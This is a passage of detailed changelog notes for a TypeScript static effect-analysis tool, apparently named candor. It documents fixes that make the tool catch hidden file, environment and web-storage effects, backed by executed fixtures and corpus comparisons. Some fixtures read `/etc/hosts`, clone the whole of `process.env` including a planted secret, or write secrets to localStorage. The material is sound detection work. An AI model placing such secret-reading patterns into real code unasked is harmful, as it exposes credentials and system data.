  and it answered right for the wrong reason; `Reflect.get` is generic (`P extends PropertyKey`), so
  `k` kept type `K` and it answered wrong. A guard that passes because of an overload's shape is one
  TypeScript release from flipping.

  An UNCONSTRAINED `<K>` fails OPEN — nothing is proven, so nothing may be excluded. The DENYLIST
  direction R247 exists to keep is preserved and pinned: `K extends string`, plain `string`, a literal
  and a literal union over a symbol-named accessor all stay correctly silent (0 executed — no legal key
  reaches the accessor), and the mirror (`K extends symbol` over a STRING-named accessor) now stops
  charging, with a positive twin beside it so the control cannot pass by being inert. Corpus A/B over
  fresh zod / hono / got / zx: the constraint-expansion branch fires **0** times (calibrated to 46
  expansions / 23 verdict flips on the fixture matrix).

- **⚠ CARDINAL SIN FIXED (SOUNDNESS R282) — AN ACCESSOR'S CLASS OVERRIDES WERE NEVER CONSULTED, AND
  `abstract` WAS THE TRIGGER, NOT THE CLASS.** (Row id supplied by the coordinator.)
  `recordAccessorHit` edged into the declaration resolution landed on — for a base-typed receiver, the
  BASE's accessor — and stopped. Nothing consulted `classOverrides`, so a subclass override's effects
  never reached the caller. The METHOD path one arm over does exactly this, off the SAME index, which
  already keys accessor declarations: its indexing loop matches `isGetAccessorDeclaration` explicitly.
  The index knew; the consumer never asked.

  **The filing row named `abstract get` — a declaration with no body — and that is the trigger, not
  the class.** A CONCRETE base accessor WITH a body fails identically, and that is the shape real code
  has. EXECUTED, node 22.12.0, counting real `fs.appendFileSync` calls, receiver typed as the base:

  | shape | executed | caller |
  |---|---|---|
  | `abstract class T { abstract get val(): string; }` + override | 1 real write | **ABSENT** |
  | `class T { get val() { return "b"; } }` + `override get val()` | 1 real write | **ABSENT** |
  | `class T { m() { return "b"; } }` + `override m()` | 1 real write | `['Fs']` — the control |

  In a tree containing nothing else, `pure <caller>` and `deny Fs <caller>` both exit 0 with the scope
  BINDING, `deny Unknown` exits 0, and blanket `deny Fs` exits 1 only INCIDENTALLY, via the
  independently-reported `TImpl.get val` unit — never via the caller, which was not judged at all.

  Bounded exactly as the method path is: the fan-out is scoped to the RECEIVER's static-type subtree
  when the receiver pins a local class (a sibling subclass's override is type-impossible on that path);
  past `CHA_FANOUT_LIMIT`, or with any override not minted as a unit, it DISCLOSES rather than dropping
  what it could not enumerate. A base accessor no subclass overrides has no index entry, so that answer
  is preserved byte-for-byte. Corpus A/B over fresh zod / hono / got / zx: `recordAccessorHit`'s
  local-edge branch fires **957** times and the new fan-out branch inside it **0** — none of those
  accessors has a local subclass override in those four repos.

- **⚠ CARDINAL SIN FIXED (SOUNDNESS R281) — `globalThis.structuredClone(process.env)` WAS SILENT IN
  BOTH DIRECTIONS, SIX COMMITS AFTER THE COMMIT THAT FIXED EXACTLY THIS CLASS.** (Row id supplied by
  the coordinator.) `f58dc0f` fixed FIVE member-keyed arms — `Object.assign`, `Reflect.set`,
  `Object.keys`, … — by routing them through one authority, `globalBuiltinCallee`. `structuredClone`
  is not a member of anything; it is a BARE global in its own table (`ENV_TOUCHING_GLOBAL`), and both
  consumers of that table still tested `ts.isIdentifier(callee)`, which a qualified spelling is not.
  R252, six commits later, then added the SECOND consumer with the same identifier test — born with
  the hole its sibling commit had just closed.

  MEASURED at `9a0cfd9`, three isolated trees each containing exactly one exported function:

  | spelling | `functions[]` | `deny Env` | `deny Unknown` | `deny Env Unknown` | `pure <fn>` | `deny Env <fn>` |
  |---|---|---|---|---|---|---|
  | `structuredClone(process.env)` | `[["src.only.leak",["Env"]]]` | 1 | 0 | 1 | 1 | 1 |
  | `globalThis.` / `window.` / `self.` | **`[]`** | **0** | **0** | **0** | **0** | **0** |

  The scoped rules BOUND in every case (a bogus name prints `matched NO function`; these did not), so
  there is no incidental catch anywhere — a whole-environment read reported as nothing at all. This is
  the only finding of its round that a BLANKET policy is silent on too. EXECUTED on node 22.12.0 with
  `window`/`self` bound to `globalThis` as a browser and a worker bind them: each spelling really
  clones all 66 environment variables, a planted `CANDOR_SECRET` among them. The row that filed this
  asserted `window.`/`self.` were identical "BY CONSTRUCTION"; they are measured here instead.

  Fixed at BOTH consumers through one new authority, `globalBareCallee`, which answers "which bare
  global does this callee name?" with the same `identIsGlobal` shadow guard the member helper uses —
  so the SPELLING widened and what counts as the global did not. Corpus A/B over fresh zod / hono /
  got / zx (1,726 rows): the qualified spelling occurs **0** times, while the bare spelling reaches
  the same arm **8** times, so the zero is a measured absence and not a dead path.

- **⚠ CARDINAL SIN FIXED (SOUNDNESS R252) — `Object.entries` / `Object.values` /
  `JSON.stringify` / `structuredClone` OVER AN OBJECT LITERAL WITH A GETTER WERE ALL SILENT, AND
  R115's COMMENT ASSERTED THE OPPOSITE WAS CORRECT.** (Row id supplied by the coordinator.) Each of
  these reads every own enumerable property's VALUE, so each invokes an own enumerable getter exactly
  as `{...o}` and `Object.assign`'s SOURCE arm do. Those two were handled (R115/R120); these were not,
  in any spelling — the caller was ABSENT from `functions[]` entirely.

  **Why it survived, which is also the constraint on the fix.** R115's comment states
  "`JSON.stringify(c)` and `Object.entries(c)` STAYING PURE IS CORRECT … (executed: 0 invocations on a
  class instance)". Every literal word is TRUE — a class accessor is prototype-installed and
  non-enumerable, so these never visit it — and FALSE for an object LITERAL, whose getter is an OWN
  enumerable property. The sentence measured the case in front of its author and then read as a general
  ruling. **So the class-instance answer is not collateral: it is correct, it must not move, and it is
  this fix's over-charge control.** The fix routes through `enumerateGetters`, whose `classBodiedGetter`
  exclusion IS R115, so the correct half is preserved by construction rather than by a second
  implementation that has to remember to agree.

  GROUND TRUTH EXECUTED (node 22.12.0), getter invocations, object LITERAL vs CLASS instance — the
  zeroes decide the list as much as the ones:

      Object.entries 1/0   Object.values 1/0   JSON.stringify 1/0   structuredClone 1/0
      Object.keys 0/0   getOwnPropertyNames 0/0   getOwnPropertyDescriptors 0/0   freeze 0/0
      seal 0/0   for..in 0/0   console.log 0/0   util.inspect 0/0   String(o) 0/0   `${o}` 0/0

  Callers now DISCLOSE `Unknown` + `reflect:accessor:<name>`, which is byte-identical to what `{...lit}`
  and `Object.assign({}, lit)` have answered over the same literal since R115/R120 — asserted as an
  identity, not as two lists that happen to agree. `deny Unknown` and `deny Unknown[reflect]` move
  exit 0 -> 1. `deny Fs` and `pure` stay 0: an object-literal accessor is not minted as a unit, so this
  is a disclosure and not an edge — the same answer `lit.token` itself gives, and the missing unit is a
  separate question reported rather than folded in here.

  **RESIDUALS, written down now rather than found later:** `console.log("%j", o)` and
  `util.inspect(o, {getters: true})` do invoke (executed 1 each) and turn on an argument this arm does
  not read; and all four read NESTED objects — `JSON.stringify({ a: lit })`, `structuredClone([lit])`
  invoke one level down (executed 1) and are still reported as nothing. All three are pinned by tests
  asserting today's answer, so closing one shows as an expectation that changed.

  **CORPUS A/B, WIDE KEY** (21 fields), same two fresh corpora as R251 — 172 roster entries, 14,977
  rows: `ADDED 0  REMOVED 0  CHANGED 0`. **That zero is SAFETY-ONLY and is labelled so here at the time
  of writing.** The arm was entered at 342 real call sites, and instrumenting the CHARGE SITE rather
  than the outer branch shows why nothing moved: across those sites the argument types carried 2,621
  properties and **zero** of them declared a getter of any kind. So the corpus cannot reach this change,
  and the zero is not evidence about it.

  **RECALL, since a corpus that cannot trigger a change is the most flattering number available.** Five
  REAL published object literals carrying getters, vendored verbatim from the corpus (axios 1.7.2
  `lib/adapters/fetch.js:32` — a feature-probe getter whose entire purpose is to observe that something
  read it; mongodb `src/mongo_client.ts:379` `MongoClient.s`, five getters; zod 3.23.8
  `src/types.ts:4473`; hono 4.4.6 `src/adapter/cloudflare-workers/websocket.ts:17`; plus one effectful
  literal so a disclosure is distinguishable from a miss), each with a consumer:

      7 caller rows  ABSENT -> disclosed;  16 accessor names disclosed, EXACTLY the 16 real getters
      those five literals declare — no fabrication, no omission
      `Object.keys` / `Object.getOwnPropertyDescriptors` over the same literals: ABSENT in both arms

- **⚠ CARDINAL SIN FIXED (SOUNDNESS R251) — `Reflect.get(t, k)` HAD NO ARM AT ALL, SO AN EFFECTFUL
  GETTER REACHED THROUGH IT WAS SILENT IN EVERY SPELLING.** (Row id supplied by the coordinator.) The
  exact mirror of the `Reflect.set` arm R116 added by widening past its own trigger, and it was never
  written. `Reflect.get` performs the ordinary [[Get]] — it runs whatever getter the property lookup
  finds — and nothing handled it. Not the unprovable-key case R240/R247 are about: it was silent for
  the plain string-literal key too, so the whole builtin was missing.

      class Src { get token() { return fs.readFileSync("/etc/hosts", "utf8"); } }
      export function go() { const s = new Src(); return Reflect.get(s, "token"); }
        before: `go` ABSENT from functions[]; over a tree with nothing else,
                `deny Fs src.only.go` exit 0 AND `pure src.only.go` exit 0, both scopes binding
        after:  `go` ["Fs"] through an EDGE into the getter; both gates exit 1

  A literal key names exactly one property and resolves to it; a runtime key falls to the unprovable
  branch and DISCLOSES `Unknown` with `reflect:accessor:dynamic-key` — R240(b)'s own tag, because
  `Reflect.get(t, k)` and `t[k]` are one operation. `enumerateTargetSetters` is now
  `enumerateTargetAccessors`, parameterised by accessor kind: one body answers both directions, which
  is the rule R247 was filed to restore after those two spellings drifted.

  GROUND TRUTH EXECUTED (node 22.12.0), getter invocations, object LITERAL vs CLASS instance:

      Reflect.get(o,"token")   literal 1  class 1      Reflect.get(o,"other")   0  0
      Reflect.get(o,k)                 1        1
      Reflect.has 0/0   ownKeys 0/0   deleteProperty 0/0   defineProperty 0/0
      getOwnPropertyDescriptor 0/0     getPrototypeOf 0/0     ← the rest of Reflect.*, swept

  The class column is why there is no `classBodiedGetter` exclusion on this path: a prototype accessor
  is not COPIED by a spread (R115) but IS found by a property LOOKUP. `Reflect.apply`/`Reflect.construct`
  do invoke user code and were already handled by the reflective-invoke arm — asserted, not assumed.

  **CORPUS A/B, WIDE KEY** (21 fields, not `inferred` alone), two fresh corpora — 7 tag-pinned TS repos
  + 165 npm packages, 172 roster entries, 14,977 rows, 149/172 entries non-empty in the pre-image:

      ADDED 0   REMOVED 0   CHANGED 1        (narrow `inferred`-only key: CHANGED 0)

  The one row is node-fetch 3.3.2 `src/headers.js:143` `Headers.constructor`, whose Proxy `get` trap
  ends in `Reflect.get(target, p, receiver)` over a class declaring `get [Symbol.toStringTag]()`. It
  gains `reflect:accessor:dynamic-key` on an `Unknown` it already carried; `inferred` is unchanged, so
  an `inferred`-keyed A/B would have reported nothing at all. Audited in full (n=1) from the package
  source, not from candor's report.

  **BRANCH REACH, counted at the CHARGE SITE and not at an outer branch:** 3 `Reflect.get` call sites
  entered the new arm across both corpora; the PINNED-charge site fired 0 times and the DISCLOSURE
  charge site fired 1 — which is exactly the one changed row, so the A/B is accounted for rather than
  merely quiet.

  **RECALL, over got 14.4.1's own unmodified `Options` (48 real getters) plus a three-line consumer:**

      Reflect.get(o, "url")           ABSENT -> edge into got's real `Options.get url` (pure, so the
                                      caller stays absent — the correct answer, and `o.url` agrees)
      Reflect.get(o, "searchParams")  ABSENT -> ["Unknown"] + edge into got's own effectful getter,
                                      which is exactly what `o.searchParams` has always answered
      Reflect.get(o, k)               ABSENT -> ONE `Unknown` disclosure, ZERO edges — not 48
                                      fabricated ones

- **⚠ CONSISTENCY FIX (SOUNDNESS R247) — WHERE THE COPIED KEY SET IS UNPROVABLE,
  `Object.assign`/`Reflect.set` NOW DISCLOSE `Unknown` INSTEAD OF CHARGING EVERY SETTER ON THE
  TARGET.** (Row id pending; the coordinator files it.) One ECMAScript operation answered two ways:
  R116's `enumerateTargetSetters` charged `['Fs']` for `Reflect.set(s, k, v)` with a runtime key,
  while R240(b) disclosed `['Unknown']` for `s[k] = v` — the same property write, the same unpinnable
  key. A scoped `deny Fs` caught one and not the other.

  Charging every setter FABRICATES (a run may invoke none of them); disclosing is honest about what is
  not known, and the family's posture is to under-report rather than fabricate. **The provable half is
  untouched:** a fresh object literal at the call site, or a string-literal `Reflect.set` key, still
  resolves to the named setters and still propagates their effects through an edge, so `deny Fs` on
  those callers still fires.

  GROUND TRUTH EXECUTED (node 22.12.0), real `fs.writeFileSync` calls, class with setters
  `token`/`other` and data property `plain`:

      Reflect.set(s, k, v)      k="token" 1   k="other" 1   k="plain" 0    at most ONE, never both
      Object.assign(s, src)     {plain} 0   {plain,token} 1   {plain,token,other} 2
      s[k] = v                  k="token" 1                                 R240(b)'s spelling
      Reflect.set(s,"token",v)  1   Object.assign(s,{token:1}) 1   Object.assign(s,{plain:1}) 0

  The invoked set is an unknown SUBSET of the declared setters, and the empty subset is reachable —
  the input the old charge fabricated on.

  GATE CONSEQUENCE, measured on isolated one-caller trees (0341b0f -> now):

      spelling          deny Fs   deny Unknown   Unknown[reflect]   Unknown[dispatch]   pure
      Reflect.set        1 -> 0      0 -> 1           0 -> 1              0 -> 0        1 -> 0
      Object.assign      1 -> 0      0 -> 1           0 -> 1              0 -> 0        1 -> 0
      s[k] = v           0 -> 0      1 -> 1           1 -> 1              0 -> 0        0 -> 0

  The three rows are now identical, which is the row's whole claim. (`pure` forbids EFFECTS and
  deliberately not the §4 `Unknown` — policy.mjs ~:1139.)

  TWO REASON TAGS, and the split is measured, not stylistic. `Reflect.set` is R240(b)'s mechanism —
  one runtime key, at most one setter — so it emits R240(b)'s own `reflect:accessor:dynamic-key`.
  `Object.assign` has a different bound (an unprovable key SET; 0..n setters, 2 measured above) and
  emits `reflect:accessor:dynamic-keyset`. Both are `reflect`, so `deny Unknown[reflect]` selects both.

  THE SYMBOL DENYLIST APPLIES TO ONE OF THEM ONLY, EXECUTED BOTH WAYS on a class whose only setter is
  `set [TAG](v)` with `TAG: unique symbol` — `Reflect.set(o, k: string)` 0 invocations,
  `Reflect.set(o, k: typeof TAG)` 1, `Object.assign(o, {a})` 0, `Object.assign(o, {a, [TAG]: 9})` 1.
  `Object.assign` copies own enumerable STRING **and SYMBOL** keys, so nothing on the target is
  provably out of reach and the guard must lift there; sharing it blindly would have made a real setter
  invocation silent. R240(b)'s two-way test now lives in one helper, `keyCouldNameAccessor`, that both
  sites and R240(b) itself call — two paths answering one question is how these spellings drifted apart
  in the first place.

  A/B, WIDE KEY (every field, not just `inferred`), 28 entries / 20,024 rows over two corpora — the
  harness's 7-project TypeScript roster and 20 npm packages (`--allow-js`; `execa` scans to 0 rows
  without it and was re-run with it rather than counted, per R242):

      ADDED 0   REMOVED 0   CHANGED 2   rows losing an inferred effect 0

  **AND THAT ZERO IS SAFETY-ONLY, said here rather than discovered later.** The changed branch is
  entered **528 times** across those 28 entries and the target declares a reachable setter **0** of
  them — instrumented, not inferred: a counter in the branch, and a counter on the pre-image's charge
  site. So the corpus proves the change is quiet; it does not price the withdrawal.

  THE RECALL HARNESS IS WHERE IT PRICES. got 14.4.1's own `Options` class (~48 real setters,
  unmodified) with a three-line consumer that applies a user options bag to it:

      applyOpts  Object.assign(o, userOpts)   PRE 48 fabricated call edges -> POST Unknown[dynamic-keyset]
      applyOne   Reflect.set(o, k, v)         PRE 48 fabricated call edges -> POST Unknown[dynamic-key]
      applyLiteral Object.assign(o, {url})    PRE = POST, exactly one edge: `Options.set url`

  96 fabricated call-graph edges withdrawn over one real class, 0 effects lost, and the provable
  control keeps its single named edge — which is what distinguishes this from a blanket withdrawal.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R240(b)) — AN UNPINNABLE KEY ON A RECEIVER THAT DECLARES
  ACCESSORS NOW DISCLOSES `Unknown` INSTEAD OF CERTIFYING THE CALLER PURE.** (Row id pending; the
  coordinator files it.) `k: string` names no finite property set, so R240(a)'s resolver has nothing
  to enumerate. Charging every declared accessor would guess which one runs; saying nothing is the
  cardinal sin. `Unknown` is the posture this same function already took eleven lines up for a
  computed-key `defineProperty` descriptor.

  EXECUTED (node 22.12.0), real writes / f58dc0f -> now:

      s[k]="x"  k: string, Session has setters       1 / ABSENT -> ["Unknown"]
      s[k]+="x"                                      2 / ABSENT -> ["Unknown"]
      return s[k]                                    1 / ABSENT -> ["Unknown"]
      a defineProperty descriptor reached the same way 1 / ABSENT -> ["Unknown"]

  GATED ON THE RECEIVER'S OWN DECLARATIONS, so it is not a blanket hedge on every `obj[k] = v`: a
  receiver declaring no accessor of this kind performs 0 real writes and stays ABSENT.

  MEASURED PRICE, two corpora, 17 entries, 6,851 rows, arm A = the R240(a) commit and arm B this one,
  everything else held constant:

      TS SOURCE  1,275 rows   ADDED 0  REMOVED 0  CHANGED(wide) 0  GAINED-Unknown 0
      NPM TREE   5,576 rows   ADDED 0  REMOVED 0  CHANGED(wide) 9  GAINED-Unknown 0

  Nine rows gained the `reflect:accessor:dynamic-key` tag on an `Unknown` they already carried; no row
  gained `Unknown`, no row lost anything, no `inferred` moved. It is not a flood.

  THE SYMBOL GUARDS RUN BOTH WAYS, AND THE CORPUS IS WHY. A string key cannot name a symbol-keyed
  property and a symbol key cannot name a string-keyed one. The first cut had only the first direction
  and priced at 0.32%; auditing those ROWS rather than the count found the mirror:

      axios 1.7.2     6 `AxiosHeaders` rows armed only by `get [Symbol.toStringTag]()`, reached as
                      `self[key]` with `key: string` — unreachable, a fabrication.
      mongoose 8      all 18 rows traced to ONE direct source, `types/objectid.js:39`
                      `ObjectId.prototype[objectIdSymbol] = true` with `objectIdSymbol: unique symbol`,
                      armed by bson's STRING-named `get id()` — also unreachable.

  With both guards the price fell to the numbers above. Both directions are pinned with their positive
  twins, and degrading either one turns its control red.

  THE LIMITS, pinned as tests rather than described: `Unknown` is a DISCLOSURE, not an effect — a
  scoped `deny Fs` over one of these callers still exits 0, while `deny Unknown` and
  `deny Unknown[reflect]` fire and `deny Unknown[dispatch]` does not. And a receiver typed `any` — the
  norm in an `--allow-js` tree — declares no properties at all, so this branch cannot see it. That half
  of R240 is still open.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R240(a)) — `s[k] = v` NEVER RESOLVED A SETTER, INCLUDING WHEN
  THE KEY'S TYPE PINNED IT TO EXACTLY THE PROPERTIES IT COULD NAME.** (Row id pending; the coordinator
  files it.) `accessorAt` resolved only a syntactic string literal, under a comment asserting that a
  dynamic key "can't be pinned to one property … resolving it would guess". True of `k: string`, FALSE
  of `k: "token" | "other"` — whose TYPE names exactly two properties, both of them setters. The same
  shape as R232/R233: true for the case in front of the author, false one spelling over.

  GROUND TRUTH IS EXECUTED (node 22.12.0) — a real `fs.appendFileSync` inside each accessor, counted by
  reading the log file back, so what is compared is the effect itself. Real writes / reported at
  f58dc0f -> reported now:

      s["token"]="x"           1 / ["Fs"]  -> ["Fs"]     k: "token"|"other"      1 / ABSENT -> ["Fs"]
      s.token="x"              1 / ["Fs"]  -> ["Fs"]     const k="token"         1 / ABSENT -> ["Fs"]
      s[k]+="x" (get AND set)  2 / ABSENT  -> ["Fs"]     k: EK / k: EK.Token     1 / ABSENT -> ["Fs"]
      s[k]||="x"               2 / ABSENT  -> ["Fs"]     k: keyof Session        1 / ABSENT -> ["Fs"]
      return s[k]  (getter)    1 / ABSENT  -> ["Fs"]     K extends keyof Session 1 / ABSENT -> ["Fs"]
      ({v: s[k]} = src)        1 / ABSENT  -> ["Fs"]     s[KEYS.primary] as const 1 / ABSENT -> ["Fs"]
      [s[k]] = arr             1 / ABSENT  -> ["Fs"]     defineProperty via k    1 / ABSENT -> ["Fs"]

  **The coordinator's row named two cells; the sweep found NINETEEN of 27 fixture cases silent at
  f58dc0f, and 16 of them are now charged.** The ones the row did not have include the most ordinary
  spelling in the language — `const k = "token"; s[k] = v`, a single literal TYPE rather than a literal
  NODE — plus every GETTER read through such a key, both compound/logical assignment forms (which
  invoke BOTH accessors), destructuring assignment targets, string enums, `keyof T`, `K extends keyof
  T`, and `Object.defineProperty` descriptors reached the same way.

  NOT AN OVER-APPROXIMATION: every name charged is one the key is DECLARED able to take. The resolver
  fails toward the pre-fix answer (silence) on anything it cannot enumerate — the denylist direction —
  and a receiver type with NO accessors stays ABSENT, executed at 0 writes, in every spelling.

  CORPUS A/B vs a `git archive` of f58dc0f, wide key, freshly cloned trees (cumulative with the
  union-receiver fix above):

      TS SOURCE  9 entries, 1,275 rows   ADDED 0  REMOVED 0  CHANGED(wide) 3  CHANGED(inferred) 0
      NPM TREE   8 entries, 5,576 rows   ADDED 0  REMOVED 0  CHANGED(wide) 0  CHANGED(inferred) 0

  BRANCH HITS: the type-pinning branch resolved **432 of 1,425** dynamic-key element accesses on the
  TS-source corpus and **1,456 of 5,566** on the npm tree — so the code is reached constantly, and it
  charges only where the receiver actually declares an accessor.

  THE ONE REAL-WORLD ROW IS THE POINT, AND AN `inferred`-KEYED DIFF WOULD HAVE MISSED IT.
  `got` v14.4.1, `source/core/options.ts:1080`, in `Options.merge`:

      this[key as keyof Options] = value;      // key: keyof Options, ~90 declared properties

  Pre-fix that site resolved NOTHING; `Options.merge` carried 5 call edges. Post-fix it carries 96,
  including 43 accessors that are themselves `Unknown` (`set url`, `set agent`, `set cookieJar`,
  `set dnsCache`, …). `inferred` did not move — `merge` was already `Unknown` from another site — so
  this fix reads as "0 rows changed" on the narrow key and as a 43-edge reconnection on the wide one.

  STILL OPEN, deliberately: an UNCONSTRAINED `k: string` on a receiver that HAS setters (R240(b)), and
  any receiver typed `any` (an `--allow-js` tree), where there is no declared property set to resolve.

- **⚠ SILENT-UNDER-REPORT FIX — a UNION-TYPED RECEIVER charged whichever accessor arm the CHECKER
  listed first.** (SOUNDNESS row id pending; the coordinator files it.) Found while sweeping the
  mechanism behind R240 rather than the case R240 named. `accessorFromSym` was a `.find` over the
  property symbol's declarations; TypeScript synthesizes ONE symbol for `x.token` where
  `x: Aa | Bb`, carrying BOTH classes' accessors in an order that is the checker's, not the source's.

  GROUND-TRUTHED BY EXECUTION (node 22.12.0), counting real `fs.appendFileSync` calls by reading the
  log file back:

      class Aa { set token(v: string) { /* pure */ } }
      class Bb { set token(v: string) { fs.appendFileSync(LOG, v); } }
      function u1(x: Aa | Bb) { x.token = "v"; }
      u1(new Aa()) -> 0 real writes      u1(new Bb()) -> 1 real write

      pre-fix (f58dc0f):  `c.u1` ABSENT from functions[]   `deny Fs` -> exit 0
      post-fix:           `c.u1` ["Fs"]                    `deny Fs` -> exit 1

  It was ORDER-DEPENDENT in a way no reader could predict: the identical program with the two classes
  written the other way round reported `Fs` pre-fix. Both file orders are pinned, in separate files.

  A union receiver is a disjunction — any arm may be the runtime value — so the answer is the UNION of
  the arms' accessors. The direction it now fails in is over-charge, never silence.

  CORPUS A/B, two corpora, wide key (`inferred`, `direct`, `unresolved`, `incomplete`, `unknownWhy`,
  `calls`, `fs`, `hosts`, `cmds`, `paths`, `netClass`, `invisible`, `declared`) against a pre-fix
  `git archive` of f58dc0f, freshly cloned trees:

      TS SOURCE  zod chalk hono got zx vue-{runtime,reactivity,compiler,shared}  1,275 rows
                 ADDED 0  REMOVED 0  CHANGED(wide) 2  CHANGED(inferred) 0
      NPM TREE   rxjs typeorm mongoose winston lodash axios express yargs        5,576 rows
                 ADDED 0  REMOVED 0  CHANGED(wide) 0  CHANGED(inferred) 0

  BRANCH-HIT COUNT, because an unchanged row is not evidence the new code ran: the multi-declaration
  branch fired **2 times in 20,812 accessor-symbol resolutions** on the TS-source corpus and **0 times
  in 68,000 on the npm tree** — so the npm arm is SAFETY-ONLY and is recorded as such. Both TS-source
  hits are the two changed rows, and both are precision GAINS, ground-truthed from package source:

      zx  `core.ProcessPromise.run` gained the call edge `core.ProcessOutput.get stdout`
          — zx/src/core.ts:268 `($.input as ProcessPromise | ProcessOutput)?.stdout`, a genuine union
          receiver in shipped code. Pre-fix only `ProcessPromise.get stdout` was resolved; the second
          arm's accessor was silently dropped. (It happens to be pure, so no effect moved — but the
          edge is the thing that would have carried one.)
      hono `jsx.dom.render.applyNode` gained `reflect:accessor:DocumentFragment.textContent` beside the
          `Element.textContent` it already had — the second arm of the same union, disclosed.

  Zero rows lost on either corpus.

- **⚠ SILENT-UNDER-REPORT FIX — the `globalThis.` QUALIFIER defeated FIVE text-keyed arms at once.**
  (SOUNDNESS row id pending; the coordinator files it.) Found by widening past R116's own trigger:
  grepping the MECHANISM — "a whole-object builtin recognised by the callee's TEXT" — rather than the
  call the row named. `globalThis.Object.assign(...)` is the same function as `Object.assign(...)`, and
  every arm that matched on text saw a different string.

  Measured at 31ce3a2, one file, `tsc --noEmit` clean, each pair differing ONLY in the qualifier:

      Object.assign(sink, {token:1})        ["Fs"]       globalThis.Object.assign(…)   ABSENT
      Reflect.set(sink, "token", 1)         ["Fs"]       globalThis.Reflect.set(…)     ABSENT
      Object.assign({}, literalWithGetter)  ["Unknown"]  globalThis.Object.assign(…)   ABSENT
      Object.keys(process.env)              ["Env"]      globalThis.Object.keys(env)   ABSENT
      Object.keys(localStorage)             ["Unknown"]  globalThis.Object.keys(ls)    ABSENT

  Five arms — R116's target-setter arm, its `Reflect.set` sibling, R115/R120's SOURCE-getter arm, the
  `process.env` whole-object arm and R113's Storage whole-object arm — of which only two are new. The
  `Env` one is the worst: a read of the entire environment, reported as nothing.

  Ground truth EXECUTED on node 22.12.0: each qualified spelling invokes the accessor exactly once, the
  same as its bare twin, and `globalThis.Object.keys(process.env)` returns the identical 66-key array.

  This is R95's `globalThis.fetch` class one builtin family over, and the fix has the same shape (§G):
  ONE authority, `globalBuiltinCallee`, that every arm asks, instead of each arm carrying its own text
  test. `globalThis` / `global` / `window` / `self` roots are accepted, with parens, `as` casts and `!`
  unwrapped — the same unwrap `identIsGlobalProcess` already performs for the process object. **The
  shadow guard moved INTO the helper**, which still runs `identIsGlobal` on the root: what counts as
  "the global" did not widen, only how it may be spelled.

  **CORPUS A/B — 200 targets (194 published npm packages + 6 refused source trees), 21,742 common rows,
  WIDE key: ADDED 0, REMOVED 0, CHANGED 0 — byte-identical.** And it is **NOT** a zero over an
  untriggered branch: the new helper resolved a qualified global callee **306 times** across the corpus
  (`location.assign` ×100, `document.createElement` ×50, `localStorage.{set,get,remove}Item` ×60,
  `history.replaceState` ×20, `crypto.randomUUID` ×15, …). None of those names is `Object.assign`,
  `Reflect.set` or a member of `ENV_TOUCHING_BUILTIN`, so nothing changed. **Stated at the time of
  writing rather than discovered later: this corpus contains no `globalThis.Object.assign`,
  `globalThis.Reflect.set` or `globalThis.Object.keys(process.env)` at all, so the A/B is an
  OVER-CHARGE CONTROL only** — 21,742 rows and 306 reaches with zero movement — and the RECALL evidence
  is the executed fixture, not the corpus.

  A side observation recorded rather than acted on: 100 of those 306 are `location.assign` reached off a
  qualified global. `location.href = url` and `location.assign(url)` are still silently pure — a
  separate residual, reported to the coordinator rather than folded in here.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R113) — `localStorage.x = secret`, the INDEX-SIGNATURE write,
  persists to disk and read PURE in BOTH lib configurations.** R109 charged `localStorage.setItem(k, v)`
  by keying on the resolved MEMBER (`decl.parent.name === "Storage"`). `Storage` also declares an index
  signature — `[name: string]: any`, in lib.dom and in @types/node's `web-globals/storage.d.ts`
  identically — so `localStorage.x = secret` resolves to no declaration, no accessor exists for the
  property arm to find, and the write was reported as nothing at all.

  Ground truth EXECUTED, node 22.12.0 with `--experimental-webstorage --localstorage-file=./ls.db`:
  process 1 runs `localStorage.x = "SECRET"` and `localStorage["tok"] = "SECRET"`; a SEPARATE process 2
  reads both back intact. The index-signature write persists to disk exactly as the `setItem` call that
  IS charged does. `debug` publishes `localStorage.debug = 'worker:*'` as its documented browser API and
  `util-deprecate/browser.js` does `global.localStorage[name]`, so this is the spelling real code uses.

  Measured at 87d0388 under `lib: ["ES2022","DOM"]`: of **18 spellings that reach the store, ONE was
  charged** (`localStorage.setItem` — the instrument proving itself able to fail) and the other
  seventeen were absent from `functions[]` with no `invisible` and no `Unknown`.

  **R109's own comment closed the door on this row** — *"the `localStorage.x = v` INDEX-SIGNATURE
  spelling is untouched and still pure — pure under @types/node too, so it is not part of this split."*
  Every literal word was true; the conclusion was not, because agreement between the two resolution
  paths is the R111 failure mode, not a safety property.

  The fix keys on the RECEIVER's type symbol — the same identity the call arm already uses, one step
  earlier in the chain, so it reaches members the interface never named — and mirrors the six shapes the
  `process.env` block already enumerates (dot/bracket access with a literal OR runtime key,
  destructuring, `in`, spread, a key-enumerating builtin, `for-in`) rather than writing a second, shorter
  list. It also gets the alias, `window.localStorage`, `sessionStorage` and `Storage`-typed-parameter
  spellings with no branch of their own.

  **Direction of failure:** it charges every member of the interface, including ones it never named —
  the denylist direction, over-charge on a receiver that is already web storage, never silence on an
  unlisted member. The fabrication guard is a declaration-FILE test (`typescript/lib/lib.*.d.ts` or
  `@types/node/`), so a project's own `interface Storage` / `class Storage` is never charged.

  `Unknown` with reason `native:Storage.<member>`, which is R109's answer verbatim: the backing store is
  not modelled. `deny Unknown[native]` fires on it and `deny Unknown[reflect]` and `deny Net` do not.

  **CORPUS A/B, TWO CORPORA, diffed on the WIDE key (16 fields, not `inferred` alone).**

      corpus                                     targets  common rows   ADDED  REMOVED  CHANGED
      194 published npm packages                     194       21,736       6        0       30
      12 real TypeScript SOURCE trees                 12        2,095       0        0        0

  **REMOVED 0 on both.** Reach, instrumented in the changed branch: the receiver predicate was evaluated
  295,860 times on the npm corpus and charged 150 times; 29,883 times on the source corpus and charged
  **zero** — none of those twelve trees touches web storage, which makes that whole corpus a 2,095-row
  over-charge control that came back byte-identical.

  Every added and changed row lives in a package that genuinely touches `Storage`: localforage (24),
  jotai (3), oidc-client-ts (3), redux-persist (3), util-deprecate (2), firebase-auth-lite (1). The four
  that moved `direct` (rather than only adding a disclosure reason) are localforage's
  `_isLocalStorageUsable` in its four builds. Ground-truthed from each package's own source:

  - `util-deprecate/browser.js:64` — `var val = global.localStorage[name];`, a runtime-key READ. Both
    `config` and its caller `deprecate` were ABSENT from `functions[]` before this. That is the exact
    line R113's row cites, in a package with tens of millions of weekly downloads.
